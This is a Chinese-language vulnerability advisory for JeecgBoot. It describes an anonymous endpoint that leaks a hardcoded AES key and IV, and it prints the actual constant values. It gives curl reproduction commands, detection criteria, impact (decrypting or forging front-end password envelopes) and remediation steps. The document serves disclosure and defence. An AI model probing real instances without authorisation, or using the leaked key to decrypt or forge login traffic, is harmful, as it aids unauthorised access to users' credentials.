# JeecgBoot /sys/getEncryptedString 匿名下发硬编码 AES 密钥与 IV

## 一、漏洞本质

JeecgBoot 的 `/sys/getEncryptedString` 位于 Shiro `anon` 白名单，零凭据返回系统用于 AES 加密传输的 key 与 iv，且二者是**编译期硬编码常量**：

```json
{"success":true,"code":200,"result":{"iv":"1234567890hjlkew","key":"1234567890adbcde"},"timestamp":1794558xxxxxx}
```

源码侧（`LoginController#getEncryptedString`）：

```java
Map<String,String> map = new HashMap(5);
map.put("key", EncryptedString.key);
map.put("iv",  EncryptedString.iv);
result.setResult(map);
```

- `EncryptedString.key` / `.iv` 是编译期常量，**所有实例相同，无随机化、无轮换**。
- `ShiroConfig` 中 `/sys/getEncryptedString` 与 `/sys/getEncryptedString/{key}` 均为 `anon`。

## 二、前置条件

- 目标为 JeecgBoot 3.x 实例（Spring Boot + Shiro/JwtFilter）。
- 真实 API 前缀必须从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取（常见 `/jeecgboot`；猜 `/jeecg-boot` 会命中 SPA 兜底 HTML）。
- 零账号 / 零 Cookie / 零 Token。
- `curl -sk --noproxy '*'` 直连（走 mitm 代理会被改写或抖动，造成假阴性）。

## 三、复现步骤

```bash
H='https://<host>'; P='/jeecgboot'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 主判据：一发定论
curl -sS -k --noproxy '*' "$H$P/sys/getEncryptedString" -H "User-Agent: $UA"
# → HTTP 200 | 124B
# {"success":true,"code":200,"result":{"iv":"1234567890hjlkew","key":"1234567890adbcde"},"timestamp":...}

# ② 阴性对照（必做）：证明不是全站无鉴权，而是 anon 名单单点开放
curl -sS -k --noproxy '*' "$H$P/sys/user/list?pageSize=1" -H "User-Agent: $UA"
# → HTTP 401 | 93B
# {"code":401,"message":"token为空!","success":false}
```

`/sys/actuator/health` 同样回 `401|93B`，进一步坐实「全站有鉴权、此叶例外」。

## 四、判据

| 观测 | 结论 |
|---|---|
| 零凭据 200 且 `result` 同时含 `key` 与 `iv` | 命中 |
| key/iv 等于 `1234567890adbcde` / `1234567890hjlkew` | 出厂硬编码常量，非会话协商 |
| 不同时间/不同会话请求返回同一对值 | 无随机化、无轮换 |
| `/sys/user/list` 无 token 回 `token为空!` | 确认是 anon 单点开放，非全站无鉴权 |

## 五、影响

1. **前端加密层完全失效**：`mLogin` 的 `password` 字段经 `AesEncryptUtil.resolvePassword()` 处理（AES 解不开则按明文处理）。持有固定 key/iv 者可离线构造任意合法密文信封，也可解密抓到的任何该系统的加密字段（口令信封、业务密文）。这层「前端加密」防的只是链路旁观者，而密钥本身被匿名拿走。
2. **可伪装成合法客户端**：第三方可完全复刻前端加密协议，绕过任何基于「只有前端才知道密钥」的隐蔽性防护。
3. 与同站其它 anon 叶（`/sys/user/passwordChange`、`/sys/user/phoneVerification`、`/sys/mLogin` 的锁定绕过）叠加，构成完整的匿名口令暴露面。

**定级 medium 的理由**：本条本身是信息泄露，不直接给权限；它把「前端加密」这一层控制归零，并为口令信封构造提供材料。若同一实例还存在 mLogin 无验证码/账号枚举/锁桶绕过，则整体风险上升。

## 六、常见失败原因

- **前缀猜错**：`/jeecg-boot` 等会落 SPA 兜底 HTML（200 但内容是 index.html），不是接口不存在。必须从 `/_app.config.js` 取 `VITE_GLOB_API_URL`。
- **接口已被移除 anon 名单**：返回 `401` `{"code":401,"message":"token为空!"}` —— 此时本条不成立（说明管理员已修）。
- **走代理**：部分实例经 mitm 代理会 TLS EOF / 响应改写，导致误判为 404。
- **只测到一个键**：老版本可能只回 `key` 不回 `iv`（IV 前端固定），判据要相应放宽。

## 七、修复建议

- 从 Shiro `anon` 名单移除 `/sys/getEncryptedString` 与 `/sys/getEncryptedString/{key}`，未登录态不下发真实密钥。
- 废弃编译期常量式 AES key/iv：改为每次会话协商（前端 RSA-OAEP 加密随机 AES 密钥），IV 每次随机。
- 若仅为兼容旧前端保留，应以特性开关默认关闭，并对返回值做鉴权绑定。
- 根本原则：前端加密只用于降低明文暴露面，不得作为唯一凭据保护手段；口令校验必须在服务端以加盐哈希比对。